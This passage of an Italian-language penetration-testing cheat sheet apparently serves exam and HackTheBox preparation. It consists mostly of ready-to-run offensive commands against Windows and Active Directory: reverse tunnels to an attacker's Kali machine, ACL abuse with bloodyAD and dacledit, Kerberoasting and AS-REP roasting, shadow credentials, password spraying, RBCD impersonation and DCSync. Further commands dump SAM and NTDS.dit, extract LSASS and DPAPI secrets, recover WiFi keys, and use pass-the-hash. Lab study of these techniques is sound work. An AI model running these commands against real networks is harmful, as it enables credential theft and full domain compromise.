> Il Golden Ticket (firmato con `krbtgt`) dà accesso a *qualsiasi* servizio del dominio: è la persistenza definitiva ma più rumorosa. Il Silver Ticket (firmato con l'hash di un singolo account di servizio) dà accesso solo a quel servizio specifico, senza mai interagire con il Domain Controller: più stealth, rilevabile solo monitorando l'account di servizio stesso.

---

## 9. Pivoting & Port Forwarding (Windows)

### 9.1 Chisel Windows Client
```bash
# 1. Su Kali: avvia server Chisel in ascolto:
#> Apri il lato server del tunnel sulla tua Kali: sarà l'agente sul target a collegarsi qui (reverse)
#- chisel server : avvia il lato server del tunnel
#- -p 8000 : porta su cui il server resta in ascolto
#- --reverse : consente ai client di richiedere reverse port forward/socks (obbligatorio per il pivoting in uscita)
chisel server -p 8000 --reverse

# 2. Sul target Windows (Reverse Port Forward di porta locale es. 3389 o 8080):
#> Porti una porta interna del target (es. RDP 3389) fino alla tua Kali, attraversando il firewall
#- chisel.exe client $TUN0:8000 : si collega al server Chisel sulla tua Kali
#- R:3389:127.0.0.1:3389 : reverse forward — la porta 3389 su Kali inoltra alla 3389 locale del target
.\chisel.exe client $TUN0:8000 R:3389:127.0.0.1:3389

# 3. SOCKS5 Proxy completo verso la subnet interna:
#> Monta un proxy SOCKS5: con proxychains raggiungi tutta la subnet interna dietro il target
#- R:socks : apre un proxy SOCKS5 reverse su Kali (default porta 1080) che esce dalla rete del target
.\chisel.exe client $TUN0:8000 R:socks
```

### 9.2 Ligolo-ng Windows Agent
```powershell
# Sul target Windows: collega l'agente a Kali
#> L'agente apre un tunnel verso Ligolo: lato Kali crei un'interfaccia tun e navighi la rete interna come fosse una VPN
#- -connect $TUN0:11601 : si collega al proxy Ligolo in ascolto sulla tua Kali (porta default 11601)
#- -ignore-cert : ignora la verifica del certificato TLS self-signed del proxy
.\ligolo-agent.exe -connect $TUN0:11601 -ignore-cert
```

### 9.3 Netsh Portproxy (Built-in Windows Port Redirection)
```powershell
# Reindirizza il traffico dalla porta 8080 della macchina Windows verso la porta 80 di Kali:
#> Redirezione di porta built-in di Windows: utile per pivotare senza caricare tool esterni che l'AV bloccherebbe
#- portproxy add v4tov4 : crea una regola di redirezione IPv4→IPv4
#- listenport=8080 listenaddress=0.0.0.0 : porta e indirizzo su cui il target resta in ascolto
#- connectport=80 connectaddress=$TUN0 : porta e indirizzo di destinazione verso cui inoltrare
#- portproxy show all : elenca tutte le regole di redirezione attive
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=$TUN0
netsh interface portproxy show all
```

### 9.4 SSH Port Forwarding (se il target ha un server SSH)
```bash
# --- Local Port Forwarding (Porta remota portata in locale su Kali) ---
#> Richiede OpenSSH Server attivo sul target (funzionalità opzionale di Windows, spesso presente su Server moderni) o WSL: porti una sua porta interna fino a te senza chisel
#- -L 8080:127.0.0.1:8080 : la porta 8080 locale (Kali) inoltra alla 8080 vista dal target
#- -N : non esegue comandi remoti (solo il tunnel)
#- -f : manda ssh in background dopo l'autenticazione
ssh -L 8080:127.0.0.1:8080 $USER@$IP -N -f

# --- Dynamic SOCKS Proxy (Tunnel SOCKS completo via SSH) ---
#> Un solo tunnel SSH diventa un proxy SOCKS verso tutta la rete raggiungibile dal target: zero tool aggiuntivi sul target
#- -D 1080 : apre un proxy SOCKS dinamico sulla porta 1080 locale
#- -N -f : nessun comando remoto, in background
ssh -D 1080 $USER@$IP -N -f                             # Usalo con proxychains!

# --- Remote Port Forwarding (Porta Kali esposta sul Target) ---
#> Esponi un tuo servizio (es. listener) sul target: utile quando è il target a dover raggiungere te
#- -R 4444:127.0.0.1:4444 : la porta 4444 sul lato remoto inoltra alla 4444 locale (Kali)
#- -N -f : nessun comando remoto, in background
ssh -R 4444:127.0.0.1:4444 attacker@$TUN0 -N -f
```

---

## 10. Flags, Persistenza & Report

```powershell
# 1. Recupero Flag Utente e Root
#> Le flag: user.txt sul Desktop dell'utente, root.txt su quello dell'Administrator — l'obiettivo della macchina
type C:\Users\*\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt

# 2. Verifica Integrità Hash SHA256 delle Flag
#> Hash SHA256 delle flag come prova nel report che le avevi davvero ottenute
Get-FileHash -Algorithm SHA256 C:\Users\*\Desktop\user.txt
Get-FileHash -Algorithm SHA256 C:\Users\Administrator\Desktop\root.txt

# 3. Snapshot dell'identità e del dominio
#> Evidenza finale per il writeup: chi sei, su quale host e in quale dominio al momento della compromissione
whoami /all
hostname
ipconfig /all
```

---

## 11. ACL Abuse & Percorso Esame EH (BloodHound → bloodyAD → Kerberoast → SeBackup)

Catena d'attacco Active Directory tipica dell'esame di Ethical Hacking e di molte macchine HTB: enumerazione SMB senza credenziali, looting share, grafo BloodHound, abuso di ACL con `bloodyAD`, targeted Kerberoasting, accesso con `evil-winrm` e privilege escalation via `SeBackupPrivilege`.

### 11.1 Enumerazione SMB Null-Session & Looting Share
Primo vettore quando non ci sono credenziali né sito web (flusso iniziale esame):
```bash
# 1. Prova guest, anonymous e sessione nulla (la null session spesso passa)
#> Primo colpo senza credenziali: guest o sessione nulla spesso bastano per elencare le share e partire
netexec smb $IP -u 'Guest' -p ''
netexec smb $IP -u '' -p ''
netexec smb $IP -u '' -p '' --shares

# 2. Enumerazione utenti via RID brute (anche con null/guest)
#> Ricavi la lista utenti del dominio anche senza login, forzando i RID: materiale per spraying e roasting
#- --rid-brute : enumera gli utenti iterando i RID (funziona anche con sessione nulla)
#- --users : elenca gli utenti del dominio (qui via account guest)
netexec smb $IP -u '' -p '' --rid-brute
netexec smb $IP -u 'guest' -p '' --users

# 3. Scansione UDP se i vettori TCP sono esauriti
#> Quando TCP non offre vettori, le porte UDP (SNMP, ecc.) possono aprire nuove strade (passo dell'esame)
sudo nmap -sU --top-ports 100 -Pn -oN scans/udp.nmap $IP

# 4. Accesso e download ricorsivo delle share leggibili
#> Scarica in blocco le share leggibili e cerca credenziali nei file (es. il db.conf dell'esame con svc-db)
smbclient //$IP/Shares -N -c 'recurse ON; prompt OFF; mget *'

# 5. Con credenziali trovate nei file (es. db.conf) rienumera le share
#> Trovate delle credenziali, rienumera le share: ora potresti vedere cartelle prima negate (READ/WRITE)
netexec smb $IP -u '$USER' -p '$PASS' --shares
```

### 11.2 BloodHound Ingestion da Linux (rusthound-ce / bloodhound-python)
Genera il grafo del dominio dalla macchina attaccante e caricalo in BloodHound CE:
```bash
# 1. rusthound-ce — raccolta veloce in Rust (metodo esame)
#> Raccolta rapida del grafo AD (metodo esame): produce lo zip da caricare in BloodHound per trovare il percorso d'attacco
#- rusthound-ce : collector BloodHound CE scritto in Rust (molto veloce)
#- -i $IP : IP del Domain Controller
#- -u '$USER' -p '$PASS' : credenziali di dominio
#- -d $DOMAIN : nome del dominio
#- -z : comprime l'output in uno zip pronto per BloodHound
rusthound-ce -i $IP -u '$USER' -p '$PASS' -d $DOMAIN -z

# 2. bloodhound-python — alternativa, raccoglie tutti i collection method
#> Alternativa in Python che raccoglie tutti i metodi: usala se rusthound-ce non è disponibile
#- -u/-p/-d : credenziali e dominio
#- -ns $IP : name server DNS (l'IP del DC)
#- -c all : tutti i collection method
#- --zip : comprime i JSON in un unico zip
bloodhound-python -u '$USER' -p '$PASS' -d $DOMAIN -ns $IP -c all --zip

# 3. Carica lo zip in BloodHound, marca l'utente come Owned e cerca:
#> Segna il tuo utente come Owned e guarda il "controllo in uscita" (WriteOwner/GenericAll): da lì parte la catena ACL
#    Shortest Paths to Domain Admins / Outbound Object Control (WriteOwner, GenericAll)
```

### 11.3 Abuso ACL con bloodyAD (WriteOwner → Owner → GenericAll → ForceChangePassword)
Catena ACL completa quando possiedi WriteOwner/WriteDacl su un principal (metodo esame):
```bash
# 1. Diventa owner dell'oggetto target (serve WriteOwner)
#> Primo anello della catena ACL dell'esame: con WriteOwner diventi proprietario del target
#- bloodyAD : tool per interrogare/modificare oggetti AD via LDAP
#- --host $IP -d $DOMAIN -u -p : DC, dominio e credenziali
#- set owner <TARGET> '$USER' : imposta il tuo utente come proprietario del target
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' set owner <TARGET> '$USER'

# 2. Concediti GenericAll / FullControl sul target (serve ora essere owner)
#> Da owner ti concedi GenericAll: ora puoi modificarlo completamente (password, SPN, chiavi)
#- add genericAll <TARGET> '$USER' : aggiunge una ACE GenericAll (pieno controllo) a tuo favore
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add genericAll <TARGET> '$USER'

# 3. ForceChangePassword — resetta la password del target senza conoscerla
#> Resetti la password del target senza conoscerla e ne prendi l'identità (se il min password age non lo blocca)
#- set password <TARGET> 'NewP@ss123!' : imposta una nuova password sul target
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' set password <TARGET> 'NewP@ss123!'

# 4. Se fallisce con 'minimum password age' -> usa invece Targeted Kerberoast (11.4)
#    o Shadow Credentials (11.6): non richiedono il reset password

# 5. Altri abusi utili di bloodyAD
#> Altri abusi diretti: aggiungerti a un gruppo privilegiato o concederti i diritti di DCSync
#- add groupMember <GROUP> '$USER' : ti aggiunge come membro del gruppo indicato
#- add dcsync '$USER' : concede al tuo utente i diritti di replica (DCSync)
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add groupMember <GROUP> '$USER'
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add dcsync '$USER'
```

### 11.4 Targeted Kerberoasting (GenericWrite/GenericAll su utente)
Se puoi scrivere su un utente ma il reset password è bloccato: assegna uno SPN, roasta, rimuovi (metodo esame):
```bash
# 1. Sincronizza l'orologio col DC (Kerberos è sensibile allo skew)
#> Kerberos rifiuta i ticket con troppo scarto d'orario: sincronizzati col DC prima di roastare
sudo timedatectl set-ntp off; sudo rdate -n $IP   # oppure: sudo ntpdate $IP

# 2. targetedKerberoast — imposta SPN temporaneo, estrae l'hash TGS-REP, pulisce
#> Quando il reset password è bloccato (min password age): assegni uno SPN al target, ne estrai l'hash e ripulisci
#- targetedKerberoast.py : assegna uno SPN temporaneo, roasta e rimuove lo SPN
#- -v : verboso (mostra cosa sta facendo)
#- -d/-u/-p : dominio e credenziali (con GenericWrite sul target)
#- --dc-ip $IP : IP del Domain Controller
python3 targetedKerberoast.py -v -d $DOMAIN -u '$USER' -p '$PASS' --dc-ip $IP

# 3. Cracka l'hash Kerberos 5 TGS-REP (etype 23) con hashcat
#> Cracca offline l'hash (modalità 13100) con rockyou: se la password è debole ottieni quella del target
hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt

# 4. Verifica le nuove credenziali ottenute
#> Conferma che le credenziali craccate siano valide prima di usarle per l'accesso
netexec smb $IP -u '<USER2>' -p '<PASS2>'
```

### 11.5 AS-REP Roasting & Kerberoasting Classico
Estrazione hash Kerberos su tutto il dominio:
```bash
# 1. AS-REP Roasting — utenti con 'Do not require preauth' (no credenziali richieste)
#> Gli utenti senza pre-auth Kerberos regalano un hash craccabile SENZA alcuna credenziale: prova sempre con una lista utenti
#- impacket-GetNPUsers $DOMAIN/ : cerca account senza pre-auth Kerberos
#- -usersfile users.txt : lista utenti da testare
#- -dc-ip $IP -no-pass -format hashcat : DC, nessuna password, formato hashcat
#- netexec ldap ... --asreproast asrep.txt : stessa cosa via NetExec, salva gli hash nel file
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -dc-ip $IP -no-pass -format hashcat
netexec ldap $IP -u '$USER' -p '$PASS' --asreproast asrep.txt

# 2. Crack AS-REP (etype 23)
#> Cracca offline l'hash AS-REP (modalità 18200) con rockyou
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt

# 3. Kerberoasting — tutti gli account con SPN (serve un utente di dominio)
#> Con un qualunque utente di dominio richiedi gli hash di tutti gli account di servizio (SPN)
#- impacket-GetUserSPNs ... -request : richiede i ticket TGS degli account con SPN
#- -outputfile kerb.txt : salva gli hash nel file
#- netexec ldap ... --kerberoasting kerb.txt : stessa cosa via NetExec
impacket-GetUserSPNs $DOMAIN/'$USER':'$PASS' -dc-ip $IP -request -outputfile kerb.txt
netexec ldap $IP -u '$USER' -p '$PASS' --kerberoasting kerb.txt

# 4. Crack TGS-REP (etype 23)
#> Cracca gli hash TGS-REP (modalità 13100): gli account di servizio usano spesso password deboli
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
```

### 11.6 Shadow Credentials (alternativa a ForceChangePassword)
Se hai GenericWrite/GenericAll su un target e il reset password è bloccato, scrivi msDS-KeyCredentialLink:
```bash
# 1. Certipy shadow — aggiunge una key credential e autentica via PKINIT
#> Alternativa pulita al reset password: scrivi una key credential sul target e autentichi via PKINIT senza cambiargli la password
certipy shadow auto -u '$USER'@$DOMAIN -p '$PASS' -account <TARGET> -dc-ip $IP

# 2. pywhisker — alternativa manuale (genera .pfx)
#> Stessa tecnica in modo manuale: aggiunge la chiave e genera un .pfx da usare per autenticarti
#- pywhisker : gestisce le Shadow Credentials (msDS-KeyCredentialLink)
#- -d/-u/-p : dominio e credenziali (con diritti sul target)
#- --target <TARGET> : l'account vittima su cui scrivere la key credential
#- --action add : aggiunge la chiave e genera il .pfx
pywhisker -d $DOMAIN -u '$USER' -p '$PASS' --target <TARGET> --action add

# 3. Ottieni TGT/NT hash dal certificato
#> Dal certificato ricavi TGT e hash NTLM del target, da usare per accedere ai suoi servizi
certipy auth -pfx <TARGET>.pfx -dc-ip $IP
```

### 11.7 Password Spraying & Validazione Credenziali
Testa una password su molti account o convalida credenziali trovate:
```bash
# 1. Spraying SMB (una password, lista utenti) — ferma al primo successo utile
#> Una password comune provata su tutti gli utenti: trova il riuso senza scattare i lockout del brute force
netexec smb $IP -u users.txt -p 'Password123!' --continue-on-success

# 2. kerbrute passwordspray (silenzioso, via Kerberos)
#> Spraying via Kerberos: più silenzioso di quello SMB e non blocca gli account
#- kerbrute passwordspray : prova una password su molti utenti via Kerberos
#- -d $DOMAIN --dc $IP : dominio e Domain Controller
#- users.txt 'Password123!' : lista utenti e la singola password da provare
kerbrute passwordspray -d $DOMAIN --dc $IP users.txt 'Password123!'

# 3. Verifica credenziali su più protocolli (winrm = accesso evil-winrm)
#> Controlla DOVE valgono le credenziali trovate: un [+] su winrm significa shell evil-winrm diretta
netexec winrm $IP -u '$USER' -p '$PASS'
netexec ldap $IP -u '$USER' -p '$PASS'

# 4. Accesso shell con credenziali o hash (Pass-The-Hash)
#> Apri la shell con password o, in Pass-the-Hash, direttamente con l'hash NTLM senza craccarlo
evil-winrm -i $IP -u '$USER' -p '$PASS'
evil-winrm -i $IP -u Administrator -H '<NTLM_HASH>'
```

### 11.8 Mappa BloodHound: Edge → Comando di Abuso (dacledit, owneredit, net rpc, RBCD)
Per ogni relazione evidenziata da BloodHound (scheda "Linux Abuse") il comando pronto da Kali. Variante Kerberos: dopo `export KRB5CCNAME=ticket.ccache` aggiungi `-k -no-pass` al posto della password.
```bash
# 1. WriteOwner → diventa proprietario dell'oggetto (owneredit)
#> Primo passo quando BloodHound mostra WriteOwner: prendendo la proprietà potrai poi modificarne la DACL
#- owneredit.py : cambia il proprietario di un oggetto AD
#- -action write : scrive (applica) la modifica
#- -new-owner '$USER' : il nuovo proprietario (tu)
#- -target '<TARGET>' : l'oggetto di cui prendere la proprietà
#- '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP : credenziali e Domain Controller
owneredit.py -action write -new-owner '$USER' -target '<TARGET>' '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP

# 2. WriteDacl / Owner → concediti FullControl sull'oggetto (dacledit)
#> Con WriteDacl (o dopo esserne owner) ti scrivi una ACE di FullControl: ottieni pieno controllo del target
#- dacledit.py : legge/modifica la DACL (le ACE) di un oggetto
#- -action write -rights FullControl : aggiunge una ACE di pieno controllo
#- -principal '$USER' : a chi dare il diritto (tu)
#- -target '<TARGET>' : l'oggetto su cui scrivere la ACE
dacledit.py -action write -rights FullControl -principal '$USER' -target '<TARGET>' '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP

# 3. FullControl su una OU con ereditarietà — variante Kerberos (-k -no-pass)
#> GenericAll su una OU: con -inheritance il diritto scende su tutti gli oggetti figli (utenti/computer dentro)
#- -inheritance : rende la ACE ereditabile dagli oggetti figli della OU
#- -target-dn '<OU_DN>' : la OU indicata col suo Distinguished Name
#- -k -no-pass : usa il ticket Kerberos in KRB5CCNAME invece della password
dacledit.py -action write -rights FullControl -inheritance -principal '$USER' -target-dn '<OU_DN>' '$DOMAIN'/'$USER' -k -no-pass -dc-ip $IP

# 4. WriteDacl sul dominio → concediti i diritti di DCSync, poi dumpa
#> Se controlli la DACL dell'oggetto dominio, aggiungi i diritti di replica e fai DCSync: game over
#- -rights DCSync : aggiunge le ACE di replica (Get-Changes / Get-Changes-All)
#- -target-dn '<DOMAIN_DN>' : l'oggetto dominio (es. DC=target,DC=htb)
#- impacket-secretsdump ... -just-dc : subito dopo, esegue il DCSync
dacledit.py -action write -rights DCSync -principal '$USER' -target-dn '<DOMAIN_DN>' '$DOMAIN'/'$USER':'$PASS' -dc-ip $IP
impacket-secretsdump '$DOMAIN'/'$USER':'$PASS'@$IP -just-dc

# 5. ForceChangePassword → resetta la password del target (net rpc / rpcclient)
#> Edge ForceChangePassword: cambi la password del target senza conoscerla e ne usi l'account
#- net rpc password '<TARGET>' 'NewP@ss123!' : imposta la nuova password del target
#- -U "$DOMAIN"/"$USER"%"$PASS" : le tue credenziali (formato dominio/utente%pass)
#- -S $IP : server (Domain Controller) a cui collegarsi
#- rpcclient ... setuserinfo2 <TARGET> 23 '...' : equivalente via rpcclient (livello 23 = password)
net rpc password '<TARGET>' 'NewP@ss123!' -U "$DOMAIN"/"$USER"%"$PASS" -S $IP
rpcclient -U '$DOMAIN/$USER%$PASS' $IP -c "setuserinfo2 <TARGET> 23 'NewP@ss123!'"

# 6. GenericAll/AddMember su GRUPPO → aggiungiti al gruppo (net rpc / bloodyAD)
#> GenericAll/AddMembers su un gruppo privilegiato: ti ci infili dentro ed erediti i suoi diritti
#- net rpc group addmem '<GROUP>' '$USER' : aggiunge l'utente al gruppo via RPC
#- -U .../-S $IP : credenziali e server
#- bloodyAD ... add groupMember : stessa azione via bloodyAD (LDAP)
net rpc group addmem '<GROUP>' '$USER' -U "$DOMAIN"/"$USER"%"$PASS" -S $IP
bloodyAD --host $IP -d $DOMAIN -u '$USER' -p '$PASS' add groupMember '<GROUP>' '$USER'

# 7. AddKeyCredentialLink (GenericWrite) → Shadow Credentials → PKINIT
#> GenericWrite su utente/computer: scrivi msDS-KeyCredentialLink e autentichi via certificato senza toccare la password
certipy shadow auto -u '$USER'@$DOMAIN -p '$PASS' -account '<TARGET>' -dc-ip $IP

# 8. AllowedToAct (RBCD) → crea un computer e configura la delega
#> Edge AddAllowedToAct: crei un computer tuo, lo autorizzi a impersonare sul target e ottieni un ticket come Administrator
#- addcomputer.py -computer-name 'EVIL$' -computer-pass ... : crea un account computer controllato da te
#- rbcd.py -delegate-to <TARGET$> -delegate-from EVIL$ -action write : configura la delega RBCD sul target
#- getST.py -spn 'cifs/<target>' -impersonate Administrator : richiede il ticket come Administrator via S4U
addcomputer.py -computer-name 'EVIL$' -computer-pass 'Pass123!' -dc-ip $IP '$DOMAIN/$USER:$PASS'
rbcd.py -delegate-to '<TARGET_COMPUTER$>' -delegate-from 'EVIL$' -action write '$DOMAIN/$USER:$PASS' -dc-ip $IP
getST.py -spn 'cifs/<target.fqdn>' -impersonate Administrator -dc-ip $IP '$DOMAIN/EVIL$:Pass123!'

# 9. Equivalenti PowerView (da shell su host joinato al dominio)
#> Stessi abusi ma da una shell Windows con PowerView: utili quando non hai connettività diretta al DC da Kali
powershell -c "Set-DomainObjectOwner -Identity <TARGET> -OwnerIdentity '$USER'"
powershell -c "Add-DomainObjectAcl -TargetIdentity <TARGET> -PrincipalIdentity '$USER' -Rights All"
powershell -c "Add-DomainGroupMember -Identity '<GROUP>' -Members '$USER'"
```

---

## 12. Privilege Escalation Estesa — SeBackup/SeRestore & Credential Hunting

Vettori di escalation locale Windows oltre la sezione 7: abuso di privilegi di backup (chiave nell'esame) e caccia avanzata a credenziali.

### 12.1 SeBackupPrivilege / SeRestorePrivilege — Dump SAM/SYSTEM/NTDS
Con SeBackupPrivilege puoi leggere qualunque file e dumpare gli hash (metodo esame):
```powershell
# 1. Conferma i privilegi disponibili
#> Cerca SeBackupPrivilege/SeRestorePrivilege: danno la lettura di QUALSIASI file → via diretta al dump degli hash (metodo esame)
whoami /priv

# 2. Esporta gli hive SAM e SYSTEM dal registro (da shell sul target)
#> Con SeBackup leggi gli hive protetti ed esportali: SAM+SYSTEM contengono gli hash NTLM degli account locali
#- reg save : esporta un ramo del registro in un file
#- hklm\sam / hklm\system : gli hive SAM (hash locali) e SYSTEM (boot key)
#- C:\Temp\sam / ...\system : file di destinazione
reg save hklm\sam C:\Temp\sam
reg save hklm\system C:\Temp\system

# 3. Scaricali sulla macchina attaccante (da Evil-WinRM: download sam / download system)
#> Porti gli hive sulla tua Kali per estrarre gli hash offline (comando download di Evil-WinRM)
download C:\Temp\sam
download C:\Temp\system
```
```bash
# 4. Estrai gli hash NTLM locali con pypykatz (o impacket-secretsdump)
#> Ricostruisci offline gli hash NTLM locali dagli hive, incluso quello dell'Administrator locale
#- pypykatz registry --sam sam system : estrae gli hash dagli hive SAM+SYSTEM
#- impacket-secretsdump -sam sam -system system LOCAL : equivalente Impacket (modalità offline LOCAL)
pypykatz registry --sam sam system
impacket-secretsdump -sam sam -system system LOCAL

# 5. Pass-The-Hash come Administrator con l'hash ottenuto
#> Usi l'hash dell'Administrator in Pass-the-Hash per accedere: root senza craccare nulla (chiusura dell'esame)
evil-winrm -i $IP -u Administrator -H '<ADMIN_NTLM_HASH>'
```
```powershell
# 6. Su un Domain Controller: dump di NTDS.dit via diskshadow + robocopy
#> Su un DC, NTDS.dit è in uso: lo copi da una shadow copy VSS con robocopy /b, che sfrutta SeBackup per ignorare l'ACL
#- diskshadow /s script.txt : esegue uno script diskshadow che crea una shadow copy (es. monta X:)
#- robocopy /b X:\Windows\NTDS . ntds.dit : /b = modalità backup (usa SeBackup, ignora le ACL)
#- reg save hklm\system ... : salva l'hive SYSTEM con la boot key
diskshadow /s script.txt      # crea snapshot VSS dell'unità C:
robocopy /b X:\Windows\NTDS . ntds.dit
reg save hklm\system C:\Temp\system
```
```bash
# 7. Estrai tutti gli hash di dominio da NTDS.dit
#> Da NTDS.dit + SYSTEM estrai offline gli hash di TUTTO il dominio: compromissione totale dal privilegio di backup
#- -ntds ntds.dit : database AD copiato dal DC
#- -system system : hive SYSTEM con la chiave di decifratura
#- LOCAL : parsing offline dei file (nessuna connessione)
impacket-secretsdump -ntds ntds.dit -system system LOCAL
```

### 12.2 Credential Hunting Avanzato (Registry, DPAPI, Autologon, WiFi)
Ricerca sistematica di credenziali salvate sul sistema:
```powershell
# 1. Autologon in chiaro nel registro
#> La password di autologon è salvata in chiaro nel registro: controllo rapido che ripaga spesso
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword"

# 2. Credenziali salvate e cmdkey
#> Credenziali memorizzate dal sistema (cmdkey) e sessioni salvate di PuTTY/WinSCP: spesso riusabili su altri host
cmdkey /list
reg query HKCU\Software\SimonTatham\PuTTY\Sessions   # sessioni PuTTY/WinSCP

# 3. Ricerca ricorsiva di stringhe sensibili nei file
#> Cerca "password" nei file e nei formati sensibili (.kdbx di KeePass, web.config): credenziali lasciate in giro
#- findstr /s : ricerca ricorsiva nelle sottocartelle
#- /i : case-insensitive
#- "password pass pwd" : stringhe da cercare (spazio = OR)
#- Get-ChildItem -Include ... -Recurse : cerca i file sensibili (KeePass, web.config, unattend.xml)
findstr /si "password pass pwd" C:\*.xml C:\*.ini C:\*.txt C:\*.config 2>nul
Get-ChildItem -Path C:\ -Include *.kdbx,*.config,unattend.xml,web.config -Recurse -EA SilentlyContinue

# 4. Password WiFi salvate
#> Le password delle reti WiFi salvate sono recuperabili in chiaro: a volte coincidono con password di dominio
#- netsh wlan show profile : elenca i profili WiFi salvati
#- name="<SSID>" key=clear : mostra la password in chiaro del profilo indicato
netsh wlan show profile
netsh wlan show profile name="<SSID>" key=clear
```
```bash
# 5. DPAPI — decripta blob/credenziali salvate (da remoto con netexec)
#> DPAPI protegge password del browser, WiFi e credenziali salvate: il modulo le estrae e decifra da remoto
#- netexec smb ... -M dpapi : modulo che estrae e decifra i segreti protetti da DPAPI
netexec smb $IP -u '$USER' -p '$PASS' -M dpapi
# 6. LSASS dump remoto per hash in memoria
#> Dumpa LSASS da remoto e ne estrae hash/password degli utenti loggati, senza toccare il disco del target
#- netexec smb ... -M lsassy : modulo che dumpa LSASS da remoto ed estrae le credenziali in memoria
netexec smb $IP -u '$USER' -p '$PASS' -M lsassy
```

---

## 🔗 Risorse Esterne Fondamentali

- 🪟 **Binari & Script Living-Off-The-Land**: [LOLBAS Project](https://lolbas-project.github.io/)
- 🏰 **Metodologia Approfondita Active Directory**: [HackTricks Active Directory](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)
- 💉 **Payload Windows & Injection**: [PayloadsAllTheThings Windows](https://github.com/swisskyrepo/PayloadsAllTheThings)
- 🐍 **Suite Impacket Ufficiale**: [Fortra Impacket GitHub](https://github.com/fortra/impacket)
- 📜 **Active Directory Certificate Services**: [Certipy GitHub](https://github.com/ly4k/Certipy)
- 🐚 **Reverse Shell Generator**: [RevShells](https://www.revshells.com/)
